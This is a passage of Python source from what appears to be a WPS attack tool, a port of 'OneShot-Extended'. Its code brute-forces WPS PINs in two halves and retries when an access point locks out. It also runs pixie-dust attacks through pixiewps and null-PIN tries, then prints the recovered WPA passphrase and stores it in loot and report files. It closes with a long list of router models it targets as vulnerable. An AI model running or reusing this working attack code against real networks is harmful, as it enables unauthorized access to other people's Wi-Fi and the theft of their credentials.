            t0 = time.time()

            if pbc_mode:
                if bssid:
                    info("WPS push-button connection to %s ..." % bssid)
                    cmd = "WPS_PBC %s" % bssid
                else:
                    info("WPS push-button connection ...")
                    cmd = "WPS_PBC"
            else:
                info("trying PIN '%s' ..." % pin)
                cmd = "WPS_REG %s %s" % (bssid, pin)

            if bssid:
                self.pixie.BSSID = bssid.upper()

            reply = self._dial(cmd)
            if "OK" not in reply:
                self.status.STATUS = "WPS_FAIL"
                bad("wpa_supplicant refused %s: %s" % (cmd.split()[0], reply.strip() or "no reply"))
                if "UNKNOWN COMMAND" in reply:
                    hint("your wpa_supplicant is built without WPS support (needs CONFIG_WPS=y)")
                return False

            while True:
                if not iface_is_up(self.iface):
                    bad("interface %s is no longer up - aborting" % self.iface)
                    self.status.STATUS = "WPS_FAIL"
                    break
                if self.proc is None or self.proc.stdout is None:
                    self.status.STATUS = "WPS_FAIL"
                    break
                line = self.proc.stdout.readline()
                if not line:
                    self.status.STATUS = self.status.STATUS or "WPS_FAIL"
                    break
                keep_going = self._handle_line(line, pbc_mode=pbc_mode)
                if not keep_going or self.status.STATUS in ("WSC_NACK", "GOT_PSK", "WPS_FAIL"):
                    break
                if self.status.STATUS == "WPS_TIMEOUT":
                    warn("WPS timeout after %ds - restarting wpa_supplicant" %
                         int(time.time() - t0))
                    if not self._restart():
                        self.status.STATUS = "WPS_FAIL"
                        return False
                    reply = self._dial(cmd)
                    if "OK" not in reply:
                        self.status.STATUS = "WPS_FAIL"
                        return False
                    self.status.clear()
                    continue

            self._send("WPS_CANCEL")

            if retry_on_lock and self.status.LOCKED:
                warn("%s is WPS locked - retrying in %ds (Ctrl-C to stop)" %
                     ((bssid or "AP"), int(self.timeout)))
                time.sleep(self.timeout)
                continue
            return self.status.STATUS == "GOT_PSK"

    # ---- pin cache helpers -------------------------------------------
    @staticmethod
    def _pin_file(bssid: str) -> Path:
        return PIXIEWPS_DIR / ("%s.run" % bssid.replace(":", "").upper())

    def _load_pin(self, bssid: str) -> Optional[str]:
        p = self._pin_file(bssid)
        if not p.exists():
            return None
        try:
            return p.read_text(encoding="utf-8").strip() or None
        except Exception:
            return None

    def _save_pin(self, bssid: str, pin: Optional[str]) -> None:
        if not pin:
            return
        try:
            wps_ensure_dirs()
            p = self._pin_file(bssid)
            p.write_text(str(pin), encoding="utf-8")
            info("PIN saved in %s" % p)
        except Exception as e:
            warn("could not save PIN: %s" % e)

    def _drop_pin(self, bssid: str) -> None:
        try:
            self._pin_file(bssid).unlink()
        except OSError:
            pass

    # ---- high level ---------------------------------------------------
    def try_pin(self, bssid: str, pin: str, retry_on_lock: bool = True) -> bool:
        """One PIN attempt; returns True when the PSK came back."""
        return self._wps_connection(bssid, pin, retry_on_lock=retry_on_lock)

    def _print_creds(self, pin: Optional[str], psk: str, essid: str) -> None:
        print()
        box("WPS SUCCESS", [
            paint("WPS PIN : ", A.GRAY) + paint(str(pin), A.BYELLOW, A.BOLD),
            paint("WPA PSK : ", A.GRAY) + paint(str(psk), A.BGREEN, A.BOLD),
            paint("SSID    : ", A.GRAY) + paint(str(essid or "<hidden>"), A.BWHITE, A.BOLD),
        ], A.BGREEN)

    def single_connection(self, bssid: Optional[str] = None, pin: Optional[str] = None,
                          pbc_mode: bool = False, store_pin_on_fail: bool = False,
                          _from_pixie: bool = False) -> bool:
        """One full WPS attempt (pin / null pin / PBC / pixie dust)."""
        gen = WpsPinGen()

        if self.null_pin:
            pin = "00000000"
        elif pin is None and not pbc_mode:
            if self.pixie_dust:
                saved = self._load_pin(bssid or "")
                if saved:
                    try:
                        use = input(paint("  use previous PIN %s for %s? [n/y]: " %
                                          (saved, bssid), A.BOLD)).strip().lower()
                    except EOFError:
                        use = "n"
                    pin = saved if use != "n" else None
                if pin is None:
                    pin = gen.likely(bssid or "") or "12345670"
            else:
                pin = gen.prompt_pin(bssid or "") or "12345670"

        if pbc_mode:
            self._wps_connection(bssid, pbc_mode=True)
            bssid = self.status.BSSID or bssid
            pin = "<PBC>"
        else:
            try:
                self._wps_connection(bssid, pin, retry_on_lock=True)
            except KeyboardInterrupt:
                info("aborted")
                if store_pin_on_fail:
                    self._save_pin(bssid or "", pin)
                return False

        if self.status.STATUS == "GOT_PSK":
            self._print_creds(pin, self.status.PSK, self.status.ESSID)
            if self.write:
                write_wps_credentials(bssid or "", self.status.ESSID, pin or "", self.status.PSK)
            if self.loot is not None:
                self.loot.add_cracked(self.status.ESSID, self.status.PSK, bssid or "",
                                      "wps-supplicant")
                self.loot.save()
            if not pbc_mode and bssid:
                self._drop_pin(bssid)
            return True

        if self.pixie_dust and not _from_pixie and not self._pixie_tried:
            self._pixie_tried = True
            if self.pixie.complete():
                got = self.pixie.run(self.show_pixie, self.pixie_force)
                if got:
                    ok("pixiewps returned PIN: %s" % got)
                    return self.single_connection(bssid, got, store_pin_on_fail=True,
                                                  _from_pixie=True)
                bad("pixiewps could not recover the PIN from this AP")
                return False
            warn("not enough data for pixie-dust - this AP may not be vulnerable")
            return False

        if store_pin_on_fail and pin:
            self._save_pin(bssid or "", pin)
        return False


class WpsBruteForce:
    """Online WPS PIN brute force: 4-digit first half, then 3-digit tail."""

    def __init__(self, session: WpsSession, pin_limit: int = 0,
                 threads: int = 1) -> None:
        self.s = session
        self.mask = "0000"
        self.counter = 0
        self.times: List[float] = []
        self.last_t = time.time()
        self.started = dt.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        try:
            self.pin_limit = max(0, int(pin_limit or 0))
        except Exception:
            self.pin_limit = 0
        try:
            self.threads = max(1, min(32, int(threads or 1)))
        except Exception:
            self.threads = 1
        self.attempts = 0

    # ---- limits / candidate prefetch ---------------------------------

    def _limit_hit(self) -> bool:
        if self.pin_limit and self.attempts >= self.pin_limit:
            warn("pin limit reached (%d attempts) - stopping" % self.pin_limit)
            return True
        return False

    def _first_half_candidates(self, first_half: str) -> List[Tuple[str, str]]:
        """(first_half, pin) pairs from `first_half` to 9999."""
        fhs = ["%04d" % x for x in range(int(first_half), 10000)]

        def mk(fh: str) -> Tuple[str, str]:
            return fh, "%s000%d" % (fh, WpsPinGen.checksum(int(fh + "000")))

        if self.threads > 1 and len(fhs) > 1:
            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                return list(ex.map(mk, fhs))
        return [mk(fh) for fh in fhs]

    def _second_half_candidates(self, first_half: str,
                                second_half: str) -> List[Tuple[str, str]]:
        """(tail, pin) pairs from `second_half` to 999."""
        shs = ["%03d" % x for x in range(int(second_half), 1000)]

        def mk(sh: str) -> Tuple[str, str]:
            return sh, "%s%s%d" % (first_half, sh,
                                   WpsPinGen.checksum(int(first_half + sh)))

        if self.threads > 1 and len(shs) > 1:
            with ThreadPoolExecutor(max_workers=self.threads) as ex:
                return list(ex.map(mk, shs))
        return [mk(sh) for sh in shs]

    def _register(self, mask: str) -> None:
        now = time.time()
        self.mask = mask
        self.counter += 1
        self.times.append(now - self.last_t)
        if len(self.times) > 15:
            self.times.pop(0)
        self.last_t = now
        if self.counter >= 5:
            self.counter = 0
            self._status()

    def _status(self) -> None:
        avg = sum(self.times) / len(self.times) if self.times else 0.0
        try:
            if len(self.mask) == 4:
                pct = int(self.mask) / 11000 * 100
            else:
                pct = (10000 / 11000 + int(self.mask[4:]) / 11000) * 100
        except Exception:
            pct = 0.0
        info("%.2f%% complete @ %s (%.2fs/pin)" % (pct, self.started, avg))

    def _first_half(self, bssid: str, first_half: str) -> Optional[str]:
        for fh, pin in self._first_half_candidates(first_half):
            while True:
                if self._limit_hit():
                    return None
                if not iface_is_up(self.s.iface):
                    bad("interface %s is no longer up - aborting brute force" % self.s.iface)
                    return None

                self.attempts += 1
                self.s.try_pin(bssid, pin, retry_on_lock=False)

                if self.s.status.LOCKED:
                    warn("%s is WPS locked - retrying PIN %s in %ds" %
                         (bssid, pin, int(self.s.timeout)))
                    time.sleep(self.s.timeout)
                    continue

                if self.s.status.LAST_M > 5:
                    ok("first half of the PIN found: %s" % fh)
                    return fh

                if self.s.status.STATUS == "WPS_FAIL":
                    warn("WPS transaction failed - retrying the same PIN")
                    continue

                break

            self._register(fh)
            if self.s.delay:
                time.sleep(self.s.delay)

        warn("first half not found")
        return None

    def _second_half(self, bssid: str, first_half: str, second_half: str) -> Optional[str]:
        for sh, pin in self._second_half_candidates(first_half, second_half):
            while True:
                if self._limit_hit():
                    return None
                if not iface_is_up(self.s.iface):
                    bad("interface %s is no longer up - aborting brute force" % self.s.iface)
                    return None

                self.attempts += 1
                self.s.try_pin(bssid, pin, retry_on_lock=False)

                if self.s.status.LOCKED:
                    warn("%s is WPS locked - retrying PIN %s in %ds" %
                         (bssid, pin, int(self.s.timeout)))
                    time.sleep(self.s.timeout)
                    continue

                if self.s.status.LAST_M > 6:
                    return pin

                if self.s.status.STATUS == "WPS_FAIL":
                    warn("WPS transaction failed - retrying the same PIN")
                    continue

                break

            self._register(first_half + sh)
            if self.s.delay:
                time.sleep(self.s.delay)

        return None

    def smart_bruteforce(self, bssid: str, start_pin: Optional[str] = None) -> bool:
        """Brute force with session save/resume (survives Ctrl-C)."""
        wps_ensure_dirs()
        sf = SESSIONS_DIR / ("%s.run" % bssid.replace(":", "").upper())

        if not start_pin or len(start_pin) < 4:
            mask = "0000"
            if sf.exists():
                try:
                    prev = sf.read_text(encoding="utf-8").strip()
                except Exception:
                    prev = ""
                if prev:
                    try:
                        ans = input(paint("  restore previous session for %s (mask %s)? [n/y]: " %
                                          (bssid, prev), A.BOLD)).strip().lower()
                    except EOFError:
                        ans = "y"
                    if ans == "n":
                        mask = "0000"
                    else:
                        mask = prev
        else:
            mask = start_pin[:7]

        self.mask = mask
        got = False
        try:
            if len(mask) == 4:
                first = self._first_half(bssid, mask)
                if first and self.s.status.STATUS != "GOT_PSK":
                    self._second_half(bssid, first, "001")
            elif len(mask) == 7:
                self._second_half(bssid, mask[:4], mask[4:])
            got = self.s.status.STATUS == "GOT_PSK"
        except KeyboardInterrupt:
            info("aborted - session saved")
            try:
                sf.write_text(self.mask, encoding="utf-8")
                info("session saved in %s" % sf)
            except Exception:
                pass
            raise
        if not got and self.pin_limit and self.attempts >= self.pin_limit:
            try:
                sf.write_text(self.mask, encoding="utf-8")
                info("pin limit reached - session saved in %s (run again to resume)" % sf)
            except Exception:
                pass
        if got:
            try:
                sf.unlink()
            except OSError:
                pass
        else:
            # keep the progress so the next run can resume where it stopped
            try:
                sf.write_text(self.mask, encoding="utf-8")
            except Exception:
                pass
        return got


# =====================================================================
#  WPS / wireless system helpers  (OneShot-Extended port)
# =====================================================================

def is_android() -> bool:
    return hasattr(sys, "getandroidapilevel") or Path("/system/build.prop").exists()


class AndroidWifi:
    """Turn Android's Wi-Fi framework off so it stops holding the driver."""

    def __init__(self) -> None:
        self.always_scan = 0

    def store_state(self) -> None:
        rc, out = run_rc(["settings", "get", "global", "wifi_scan_always_enabled"], timeout=10)
        if rc == 0:
            self.always_scan = 1 if out.strip() == "1" else 0
        else:
            self.always_scan = 1

    def disable(self, force: bool = False) -> None:
        if not is_android():
            return
        info("android: disabling wifi")
        try:
            subprocess.run(["cmd", "wifi", "set-wifi-enabled", "disabled"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15)
        except Exception:
            pass
        if self.always_scan or force:
            try:
                subprocess.run(["cmd", "-w", "wifi", "set-scan-always-available", "disabled"],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15)
            except Exception:
                pass
        time.sleep(3)

    def enable(self, force: bool = False) -> None:
        if not is_android():
            return
        info("android: enabling wifi back")
        try:
            subprocess.run(["cmd", "wifi", "set-wifi-enabled", "enabled"],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15)
        except Exception:
            pass
        if self.always_scan or force:
            try:
                subprocess.run(["cmd", "-w", "wifi", "set-scan-always-available", "enabled"],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=15)
            except Exception:
                pass


def mtk_wifi(on: bool) -> bool:
    """MediaTek: toggle /dev/wmtWifi (the interface vanishes when wifi is off)."""
    dev = Path("/dev/wmtWifi")
    if not dev.exists() or not dev.is_char_device():
        bad("/dev/wmtWifi not found (MediaTek SoC only)")
        return False
    try:
        os.chmod(dev, 0o644)
        dev.write_text("1" if on else "0", encoding="utf-8")
        return True
    except Exception as e:
        bad("could not toggle MediaTek wifi device: %s" % e)
        return False


def iface_ctl(iface: str, action: str = "up") -> int:
    """ip link set <iface> up/down, with RF-kill detection + unblock."""
    rc, out = run_rc(["ip", "link", "set", iface, action], root=True, timeout=15)
    if "RF-kill" in out:
        warn("RF-kill is blocking the interface - unblocking")
        if has("rfkill"):
            run(["rfkill", "unblock", "wifi"], root=True, timeout=15)
        else:
            warn("rfkill utility is not available")
        return 0
    if rc != 0:
        line = (out.strip().splitlines() or [""])[0]
        if line:
            warn(line[:200])
    return rc


def iface_is_up(iface: str) -> bool:
    rc, out = run_rc(["ip", "link", "show", iface], timeout=5)
    if rc != 0:
        return False
    return "UP" in out


def list_interfering_procs() -> List[Tuple[int, str]]:
    """Processes holding a generic-netlink socket (they fight the interface)."""
    pids = set()
    try:
        with open("/proc/net/netlink", "r", encoding="utf-8", errors="replace") as f:
            next(f, None)
            for line in f:
                p = line.split()
                if len(p) > 2 and p[1] == "16":
                    try:
                        pids.add(int(p[2]))
                    except ValueError:
                        pass
    except OSError:
        return []
    pids.discard(os.getpid())
    out: List[Tuple[int, str]] = []
    for pid in sorted(pids):
        if pid <= 0:
            continue
        try:
            has_sock = False
            for e in os.scandir("/proc/%d/fd" % pid):
                try:
                    if "socket" in os.readlink(e.path):
                        has_sock = True
                        break
                except OSError:
                    continue
            if not has_sock:
                continue
            comm = Path("/proc/%d/comm" % pid).read_text(
                encoding="utf-8", errors="replace").strip()
            if comm == "system_server":   # killing it soft-reboots the phone
                continue
            out.append((pid, comm))
        except OSError:
            continue
    return out


def warn_interfering(iface: str) -> None:
    procs = list_interfering_procs()
    if procs:
        warn("another process is using %s: %s" % (
            iface, ", ".join("%s (PID %d)" % (n, p) for p, n in procs)))
        hint("add --kill to stop them automatically (--restore brings them back)")


def kill_interfering_procs() -> None:
    procs = list_interfering_procs()
    saved: List[Any] = []
    for pid, name in procs:
        try:
            raw = Path("/proc/%d/cmdline" % pid).read_bytes().split(b"\0")
            cmdline = [os.fsdecode(a) for a in raw if a]
            if not cmdline:
                continue
            uid = 0
            for line in Path("/proc/%d/status" % pid).read_text(
                    encoding="utf-8", errors="replace").splitlines():
                if line.startswith("Uid:"):
                    uid = int(line.split()[1])
                    break
            exe = os.readlink("/proc/%d/exe" % pid)
            os.kill(pid, signal.SIGTERM)
            warn("terminated %s (PID %d)" % (name, pid))
            saved.append([pid, name, cmdline, uid, exe])
            time.sleep(1.5)
        except (OSError, ValueError) as e:
            warn("could not terminate %s: %s" % (name, e))
    if saved:
        try:
            ensure_dirs()
            KILLED_FILE.write_text(json.dumps(saved, indent=1), encoding="utf-8")
        except Exception as e:
            warn("could not save killed-process list: %s" % e)


def restore_interfering_procs() -> None:
    if not KILLED_FILE.exists():
        return
    try:
        saved = json.loads(KILLED_FILE.read_text(encoding="utf-8"))
    except Exception as e:
        warn("cannot read killed-process list: %s" % e)
        return
    for rec in saved:
        try:
            _pid, name, cmdline, uid, _exe = rec
        except Exception:
            continue
        if uid != 0:
            warn("skipped %s (uid %s) - not restarting it as root" % (name, uid))
            continue
        if not cmdline:
            continue
        exe = which(cmdline[0]) or (cmdline[0] if Path(cmdline[0]).exists() else None)
        if not exe:
            warn("cannot restore %s: %s not found" % (name, cmdline[0]))
            continue
        try:
            subprocess.Popen([exe] + list(cmdline[1:]),
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            info("restored %s" % name)
        except Exception as e:
            warn("failed to restore %s: %s" % (name, e))
    try:
        KILLED_FILE.unlink()
    except OSError:
        pass


# ---- reports ---------------------------------------------------------

def write_wps_credentials(bssid: str, essid: str, pin: str, psk: str) -> None:
    """Append recovered credentials to reports/stored.{txt,csv}."""
    wps_ensure_dirs()
    csv_path = REPORTS_DIR / "stored.csv"
    txt_path = REPORTS_DIR / "stored.txt"
    if csv_path.exists():
        try:
            text = csv_path.read_text(encoding="utf-8", errors="replace")
            if ('"%s"' % bssid) in text and ('"%s"' % psk) in text:
                info("credentials for %s are already saved" % (essid or bssid))
                return
        except Exception:
            pass
    date_str = dt.datetime.now().strftime("%d.%m.%Y %H:%M")
    with open(txt_path, "a", encoding="utf-8") as f:
        f.write("%s\nBSSID: %s\nESSID: %s\nWPS PIN: %s\nWPA PSK: %s\n\n" %
                (date_str, bssid, essid, pin, psk))
    new_file = not csv_path.exists()
    with open(csv_path, "a", newline="", encoding="utf-8") as f:
        w = csv.writer(f, delimiter=";", quoting=csv.QUOTE_ALL)
        if new_file:
            w.writerow(["Date", "BSSID", "ESSID", "WPS PIN", "WPA PSK"])
        w.writerow([date_str, bssid, essid, pin, psk])
    ok("credentials saved -> %s" % csv_path)


def stored_cred_keys() -> List[Tuple[str, str]]:
    out: List[Tuple[str, str]] = []
    p = REPORTS_DIR / "stored.csv"
    if not p.exists():
        return out
    try:
        with open(p, "r", newline="", encoding="utf-8") as f:
            r = csv.reader(f, delimiter=";", quoting=csv.QUOTE_ALL)
            next(r, None)
            for row in r:
                if len(row) >= 3:
                    out.append((row[1].strip().upper(), row[2]))
    except Exception:
        pass
    return out


# ---- vulnerable device list -----------------------------------------

VULN_WSC_BUILTIN = """MI424-WR Rev.E
WLAN 1421
AirPort Extreme
Vodafone Easybox 602
Vodafone EasyBox 802
Speedport W 504V Typ A
EasyBox 803
RT-N16
RT-N10
N13U v1&v2
Fritz!box 7390
Fritz!Box 7240
FritzBox7390
Fritz!Box WLAN 3370
n150
F9K1001v1
F6D6230-4 v1000
F9K1001v1 (N150)
F7D1301 v1
F7D2301 v1
F9K1105 v1
F9K1001 v1
7800n
BiPAC 7404VGPX
WZR-HP-G300NH
WZR-HP-AG300H
Linksys E4200 v1
Valet M10
Linksys E4200
Linksys E3200 v1
WRVS4400N
UC320W
WAP4410N
RV110W
RV120W
SRP521W
SRP526W
SRP527W
SRP541W
SRP546W
SRP547W
WRP400
Linksys E1000
Lynksis E3200 v1
WRT320N
WRT610N
DIR-825
DIR-615
DIR-855
DIR-655 vB1
DIR-300 (HV - B1)
DIR-300
DIR-655 A3
DIR-457
DIR-501
DIR-600
DIR-615 Rev D+ H
DIR-615 Rev. B
DIR-635 Rev B
DIR-645
DIR-652
DIR-655
DIR-657
DIR-815
DIR-852
DAP-1360
DAP-1522
DIR-625
DIR-628
DWA125 with Ralink2870 / 3070
3G-6200nL
ECB9500
EchoLife HG521
BtHomeHiub3
E3000
WRT350N
E2500
WRT120N
WRT160Nv2
E1000
E1200
E4200
WRT54G2
WRT350Nv2.1
WAG160Nv2
WRT100
NP800n
CG3100
CG3100D
DGND3700
WNDR3700
DGN1000B
MBRN3000
WNDR3700v3
CGD24G
WGR614v8
WNR1000 (N150)
WNR3500L
WNR3500v2 (N300)
WNR200V2
WNDR3700v1
DGND3300v2
WNR3500V2
F@st 3504
SX763
Sitecom 300N WL-363
Speedport w720v
Speedport W 723V
TG784n
TG784
TG782
TL-WR1043ND
TL-WR2543ND
TL-WR1043N
TD-W8950ND
TL-MR3420
WR841N
TL-WR841ND
WR841ND
TL-WR841N
TL-WR740N
EVW3200
XWR100
P-660W-T1 v3
TALKTALK-F03653
F9K1002
WTM652
SMC7901WBRA2
SMCWBR14-N2
F@ST2864
ADSL2+ Wi-Fi N
F6D4230-4 v3 (01)
WNDR4500
TG862G
TG585 v7
LW310V2
SMC8014WN
WAP-5813n
WNR2000v3
wnr2000v2
F5D7234-4 v5
WNDR3400v2
WNDR3700V4
HG256
ESR300H
EA4500
WNDR3300
WR-741nd
SAMSUNG D7000
Linksys E4200 V1.0
WN-200R
AC1200R
AIP-W525h
SR10000
DG1670AB2
TG1672
TG1682G
TG852G
TG862A
RT-AC66U
RT-AC68U
RT-N10E
RT-N12E
RT-N15
RT-N56U
RT-N66U
SmartBox
F5D8236-4
F6D4230-4
F7D1301
F7D5301
F9K1010
F9K1102
F9K1103
F9K1105
F9K1110
BiPac 7800N
WBMR-HP-GN
DPC3939
DPC3941T
CBN-106-145-065
CH6640E
DAP 1520
DIR-605L
DIR-610N
DIR-626L
DIR-636L
DSL-2740E
GO-RT-N150
FON 2303B
ENHWI-3GN3
ESR6650
CGN2-ROG
CGN3-ACR
CGN3-ROG
CVE30360
HG532e
HG532s
HG566a
Wireless 300N 3G
E1700
EA6350
RE1000
RE3000W
RE6700
WRT110
WRT160N
WRT1900AC
WRT310N
HGW-2501GN-R2
SBG6580
C3700
DGN1000
EX2700
EX3700
EX6100
EX6200
JNR3210
PR2000
R6100
R6300
R6900P
R7000
WGR614
WN3000RP
WN3100RP
WNDR3400
WNDR3800
WNDR4300
WNR1000
WNR2000
4111N
WLM-4600
SMCD3GNV
W 921V
W724V
W 724V
TC8305C
TD5130
TG-797n
iRouteur 1104-W
APDK71
N301RT
Archer C2
Archer C20i
Archer C5
TD-W8951ND
TD-W8960N
TL-WA701ND
TL-WDR3500
TL-WR1042ND
TL-WR1043
TL-WR720N
TL-WR841HP
TEW-650AP
TEW-691GR
TEW-731BR
ZXDSL 931VII
C1000Z
Keenetic
NBG-418N
P-2812HNU-F3
P-660HN-T1A
P-660W-T1
PK5001z
VMG3312-B10A
VMG3312-B10B
VMG5313-B30
ADSL Router EV-2006-07-27
ADSL RT2860
AIR3G WSC Wireless Access Point AIR3G WSC Device
AirLive Wireless Gigabit AP AirLive Wireless Gigabit AP
APxx APxx-xxx
Archer_A9 1.0
ArcherC20i 1.0
Archer A2 5.0
Archer A5 4.0
Archer C2 1.0
Archer C2 3.0
Archer C5 4.0
Archer C6 3.20
Archer C6U 1.0.0
Archer C20 1.0
Archer C20 4.0
Archer C20 5.0
Archer C50 1.0
Archer C50 3.0
Archer C50 4.0
Archer C50 5.0
Archer C50 6.0
Archer C64
Archer MR200 1.0
Archer MR200 4.0
Archer MR400 4.2
Archer MR200 5.0
Archer VR2100 1.0
Archer VR300 1.20
Archer VR400 3.0
Archer XR500v 1.0
B-LINK 123456
Belkin AP EV-2012-09-01
DAP-1360 DAP-1360
DIR-635 B3
DIR-819 v1.0.1
DIR-842 DIR-842
DPC3928SL
DWR-921C3 WBR-0001
D-Link N Router GO-RT-N150
D-Link Router DIR-605L
D-Link Router DIR-615H1
D-Link Router DIR-655
D-Link Router DIR-809
D-Link Router GO-RT-N150
Edimax Edimax
EC120-F5 1.0
EC220-G5 2.0
EV-2009-02-06
Enhanced Wireless Router F6D4230-4 v1
Home Internet Center KEENETIC series
Home Internet Center Keenetic series
Huawei Wireless Access Point RT2860
JWNR2000v2(Wireless AP) JWNR2000v2
Keenetic Keenetic series
Linksys E5400 E5400
Linksys Wireless Access Point E5600
Linksys Wireless Access Point EA7500
Linksys Wireless Router WRT110
NBG-419N NBG-419N
Netgear AP EV-2012-08-04
NETGEAR Wireless Access Point NETGEAR
NETGEAR Wireless Access Point R6220
NETGEAR Wireless Access Point R6260
N/A EV-2010-09-20
Ralink Wireless Access Point E5600
Ralink Wireless Access Point RT2860
Ralink Wireless Access Point WR-AC1210
RTL8196E
RTL8xxx EV-2009-02-06
RTL8xxx EV-2010-09-20
RTL8xxx RTK_ECOS
RT-G32 1234
Sitecom Wireless Router 300N X2 300N
Smart Router R3 RT2860
Tenda 123456
Timo RA300R4 Timo RA300R4
TD-W8151N RT2860
TD-W8901N RT2860
TD-W8951ND RT2860
TD-W9960 1.0
TD-W9960 1.20
TD-W9960v 1.0
TD-W8968 2.0
TEW-731BR TEW-731BR
TG862G RT2860
TL-MR100 1.0
TL-MR3020 3.0
TL-MR3420 5.0
TL-MR6400 3.0
TL-MR6400 4.0
TL-WA801N 6.0
TL-WA855RE 4.0
TL-WR840N 4.0
TL-WR840N 5.0
TL-WR840N 6.0
TL-WR841N 13.0
TL-WR841N 14.0
TL-WR841HP 5.0
TL-WR842N 5.0
TL-WR845N 3.0
TL-WR845N 4.0
TL-WR850N 1.0
TL-WR850N 2.0
TL-WR850N 3.0
TL-WR1042N EV-2010-09-20
Topaz QV840.432
Trendnet router TEW-625br
Trendnet router TEW-651br
VN020-F3 1.0
VMG3312-T20A RT2860
VMG8623-T50A RT2860
WAP300N WAP300N
WAP3205 WAP3205
Wi-Fi Protected Setup Router RT-AC1200G+
Wi-Fi Protected Setup Router RT-AX55
Wi-Fi Protected Setup Router RT-N10U
Wi-Fi Protected Setup Router RT-N12
Wi-Fi Protected Setup Router RT-N12D1
Wi-Fi Protected Setup Router RT-N12VP
Wireless Access Point .
Wireless Router 123456
Wireless Router RTL8xxx EV-2009-02-06
Wireless Router Wireless Router
Wireless WPS Router
Wireless WPS Router RT-N10E
Wireless WPS Router RT-N10LX
Wireless WPS Router RT-N12E
Wireless WPS Router RT-N12LX
WN3000RP V3
WN-200R WN-200R
WPS Router RT-N65U
WPS Router DSL-AC51
WPS Router DSL-AC52U
WPS Router DSL-AC55U
WPS Router DSL-N14U-B1
WPS Router DSL-N16
WPS Router DSL-N17U
WPS Router RT-AC750
WPS Router RT-AC1200
WPS Router RT-AC1200_V2
WPS Router RT-AC1750
WPS Router RT-AC750L
WPS Router RT-AC1750U
WPS Router RT-AC51
WPS Router RT-AC51U
WPS Router RT-AC52U
WPS Router RT-AC52U_B1
WPS Router RT-AC53
WPS Router RT-AC57U
WPS Router RT-AC65P
WPS Router RT-AC85P
WPS Router RT-N11P
WPS Router RT-N12E
WPS Router RT-N12E_B1
WPS Router RT-N12 VP
WPS Router RT-N12+
WPS Router RT-N14U
WPS Router RT-N56U
WPS Router RT-N56UB1
WPS Router RT-N300
WR5570 2011-05-13
XC220-G3v 1.0
XN020-G3v 1.0
ZyXEL NBG-416N AP Router
ZyXEL NBG-416N AP Router NBG-416N
ZyXEL NBG-418N AP Router
ZyXEL NBG-418N AP Router NBG-418N
ZyXEL Wireless AP Router NBG-417N
AirLive	WN-200R
Alfa Network AC1200R
Alfa Network AIP-W525h
Amped Wireless SR10000
Arris DG1670AB2
Arris TG1672
Arris TG1682G
Arris TG852G
Arris TG862A
Arris TG862G
Asus RT-AC66U
Asus RT-AC68U
Asus RT-N10E
Asus RT-N12E
Asus RT-N15
Asus RT-N56U
Asus RT-N66U
Beelin SmartBox
Belkin F5D8236-4
Belkin F6D4230-4
Belkin F7D1301
Belkin F7D5301
Belkin F9K1010
Belkin F9K1102
Belkin F9K1103
Belkin F9K1105
Belkin F9K1110
Billion	BiPac 7800N
Buffalo	WBMR-HP-GN
Cisco DPC3939
Cisco DPC3941T
Compal CBN-106-145-065
Compal CH6640E
D-Link DAP 1520
D-Link DIR-501
D-Link DIR-605L
D-Link DIR-610N
D-Link DIR-615
D-Link DIR-626L
D-Link DIR-636L
D-Link DIR-655
D-Link DSL-2740E
D-Link GO-RT-N150
Edimax FON 2303B
Encore ENHWI-3GN3
EnGenius ESR6650
Hitron CGN2-ROG
Hitron CGN3-ACR
Hitron CGN3-ROG
Hitron CVE30360
Huawei HG532e
Huawei HG532s
Huawei HG566a
Intellinet Wireless 300N 3G
Linksys	E1700
Linksys	E2500
Linksys	EA6350
Linksys	RE1000
Linksys	RE3000W
Linksys	RE6700
Linksys	WRT110
Linksys	WRT160N
Linksys	WRT1900AC
Linksys	WRT310N
Mitrastar HGW-2501GN-R2
Motorola SBG6580
NETGEAR	C3700
NETGEAR	DGN1000
NETGEAR	EX2700
NETGEAR	EX3700
NETGEAR	EX6100
NETGEAR	EX6200
NETGEAR	JNR3210
NETGEAR	PR2000
NETGEAR	R6100
NETGEAR	R6300
NETGEAR	R6900P
NETGEAR	R7000
NETGEAR	WGR614
NETGEAR	WN3000RP
NETGEAR	WN3100RP
NETGEAR	WNDR3400
NETGEAR	WNDR3700
NETGEAR	WNDR3800
NETGEAR	WNDR4300
NETGEAR	WNR1000
NETGEAR	WNR2000
Pace 4111N
Sitecom	WLM-4600
SMC	SMCD3GNV
Speedport W 921V
Speedport W724V
Speedport W 724V
Technicolor	TC8305C
Technicolor	TD5130
Technicolor	TG-797n
Teldat iRouteur 1104-W
TI APDK71
Totolink N301RT
TP-Link	Archer C2
TP-Link	Archer C20i
TP-LInk	Archer C5
TP-Link	TD-W8951ND
TP-Link	TD-W8960N
TP-Link	TL-WA701ND
TP-Link	TL-WDR3500
TP-Link	TL-WR1042ND
TP-Link	TL-WR1043
TP-Link	TL-WR1043ND
TP-Link	TL-WR720N
TP-Link	TL-WR740N
TP-Link	TL-WR841HP
TP-Link	TL-WR841N
TRENDnet TEW-650AP
TRENDnet TEW-691GR
TRENDnet TEW-731BR
ZTE	ZXDSL 931VII
ZyXEL C1000Z
ZyXEL Keenetic
ZyXEL NBG-418N
ZyXEL P-2812HNU-F3
ZyXEL P-660HN-T1A
ZyXEL P-660W-T1
ZyXEL PK5001z
ZyXEL VMG3312-B10A
ZyXEL VMG3312-B10B
ZyXEL VMG5313-B30
TP-Link Archer_A9 1.0
TP-Link Archer A2 5.0
TP-Link Archer A5 4.0
TP-Link Archer C2 1.0
TP-Link Archer C2 3.0
TP-Link Archer C5 4.0
TP-Link Archer C6U 1.0.0
TP-Link Archer C20 1.0
TP-Link Archer C20 4.0
TP-Link Archer C20 5.0
TP-Link Archer C50 1.0
TP-Link Archer C50 3.0
TP-Link Archer C50 4.0
TP-Link Archer C50 5.0
TP-Link Archer C50 6.0
TP-Link Archer MR200 1.0
TP-Link Archer MR200 4.0
TP-Link Archer MR200 5.0
TP-Link Archer VR300 1.20
TP-Link Archer VR400 3.0
TP-Link TD-W8151N RT2860
TP-Link TD-W8901N RT2860
TP-Link TD-W8951ND RT2860
